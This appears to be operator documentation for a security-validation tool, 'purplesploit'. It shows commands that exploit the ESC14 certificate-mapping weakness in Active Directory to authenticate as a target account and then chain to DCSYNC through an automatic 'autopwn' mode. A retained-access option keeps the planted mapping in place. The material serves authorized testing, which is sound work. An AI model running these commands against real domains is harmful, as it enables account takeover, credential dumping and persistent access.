# ESC14 explicit certificate mapping through `purplesploit validate`

The operator selects the CA, a client authentication template, a writable
target account, and a host that can verify the target ticket. The command
enrolls a certificate, temporarily adds a strong SKI mapping, authenticates as
the target, and verifies restoration of the target's prior mappings before
yielding a credential. Existing `altSecurityIdentities` values are preserved.
An unexpected change to those values stops the run and reports unverified
rollback for operator review.

```sh
purplesploit validate run ADCS-ESC14 \
  --domain example.test --dc-ip 198.51.100.10 \
  --user operator --password '<private>' \
  --target 198.51.100.20 \
  --param 'ca=Example-CA' \
  --param 'template=Machine' \
  --param 'target_account=pivot' \
  --param 'reauth_target=198.51.100.10' \
  --output ./validation-run --yes
```

The credential store contains the target's ticket privately. Inspect its
public metadata and rescan or run the next discovered technique as that
identity using the ordinary CLI. For example:

Add `--retain-access` to the first `validate run` command when the mapping
should remain available after proof. After target-bound authentication succeeds,
the command keeps the mapping and privately stores both the certificate PFX
and ticket. Its receipt says `retained=true`; the default command above restores
the prior mappings and stores only the recovered ticket. If private persistence
fails, the command restores the prior mappings and reports an incomplete run.
Retained mappings require deliberate later cleanup by the operator.

```sh
purplesploit validate creds list --output ./validation-run
purplesploit validate discover \
  --domain example.test --dc-ip 198.51.100.10 \
  --as-cred pivot@example.test --target 198.51.100.10 \
  --output ./validation-run
purplesploit validate run DCSYNC \
  --domain example.test --dc-ip 198.51.100.10 \
  --as-cred pivot@example.test --target 198.51.100.10 \
  --output ./validation-run --yes
```

Scenario B, which uses a pre-existing RFC822 mapping and a temporary victim
mail change, has its own [operator command](ADCS-ESC14-B-OPERATOR.md).
The computer subject mapping paths (C/D) have a separate
[operator command](ADCS-ESC14-SUBJECT-OPERATOR.md).

For a gated automatic scan → execute → rescan loop, give the same selectors to
`autopwn` and fence every destination. The engine can consume the ESC14 ticket
and continue under the target identity when discovery finds a compatible next
technique.

```sh
purplesploit validate autopwn \
  --domain example.test --dc-ip 198.51.100.10 \
  --user operator --password '<private>' \
  --scope '198.51.100.10,198.51.100.20' \
  --param 'ADCS-ESC14.ca_host=198.51.100.20' \
  --param 'ADCS-ESC14.ca=Example-CA' \
  --param 'ADCS-ESC14.template=Machine' \
  --param 'ADCS-ESC14.target_account=pivot' \
  --param 'ADCS-ESC14.reauth_target=198.51.100.10' \
  --output ./validation-run \
  --execute --dangerous --yes --allow-destructive
```

The explicit `ca_host` routes ESC14 discovery to the selected CA, so the
engine does not consider the other fenced hosts as issuing CAs.

The first command is the established live operator path. The automatic ESC14
handoff has a regression test with the real executors and an injected command
runner. This executor covers Scenario A with empty or populated mapping
baselines. Separate modules cover B and the computer DNS routes of C/D; the
user rename routes of C/D remain open. The command destroys temporary
PFX and ticket files after collecting the private ticket for the credential
store, including in retention mode after securely copying both into the store.
A concurrent change between the final baseline check and the directory
write cannot be prevented by the tool's replace operation; the readback and
rollback checks detect many such races, and a dirty result needs operator
review before continuing.
